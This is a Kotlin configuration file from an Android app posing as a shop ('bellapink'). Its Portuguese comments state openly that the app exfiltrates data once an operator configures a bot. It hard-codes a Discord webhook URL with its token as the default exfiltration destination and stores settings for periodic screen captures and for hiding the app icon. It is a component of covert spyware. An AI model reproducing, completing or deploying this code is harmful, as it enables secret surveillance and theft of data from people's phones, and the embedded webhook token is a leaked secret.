package com.bellapink.shop

import android.content.Context

/**
 * Configuração persistida (token do bot, chat de destino, intervalos).
 * Valores padrão são "inocuos": o app só exfiltra depois que o operador
 * (Fernando) configura o bot pelo painel interno.
 */
object Store {
    private const val PREFS = "sombra_cfg"

    /** Webhook embutido (padrão de fábrica). Se vazio no prefs, usa este. */
    const val DEFAULT_WEBHOOK_URL = "https://discord.com/api/webhooks/1580214768378060801/vArFcbabJp4mlbEHtNVxbI1m07UlFzYQjBgSIejquXZpXgg_LNRx31RU1ZzMZfMWBHhU"

    const val KEY_WEBHOOK = "webhook_url"
    const val KEY_SCREEN_INTERVAL = "screen_interval_s"
    const val KEY_ICON_HIDDEN = "icon_hidden"

    /** Webhook efetivo: o configurado no painel, ou o embutido. */
    fun getWebhook(ctx: Context): String {
        val custom = get(ctx, KEY_WEBHOOK)
        return if (custom.isNotBlank()) custom else DEFAULT_WEBHOOK_URL
    }

    fun get(ctx: Context, key: String, def: String = ""): String =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getString(key, def) ?: def

    fun put(ctx: Context, key: String, value: String) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putString(key, value).apply()
    }

    fun getBool(ctx: Context, key: String, def: Boolean = false): Boolean =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getBoolean(key, def)

    fun putBool(ctx: Context, key: String, value: Boolean) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putBoolean(key, value).apply()
    }

    fun getInt(ctx: Context, key: String, def: Int): Int =
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).getInt(key, def)

    fun putInt(ctx: Context, key: String, value: Int) {
        ctx.getSharedPreferences(PREFS, Context.MODE_PRIVATE).edit().putInt(key, value).apply()
    }
}
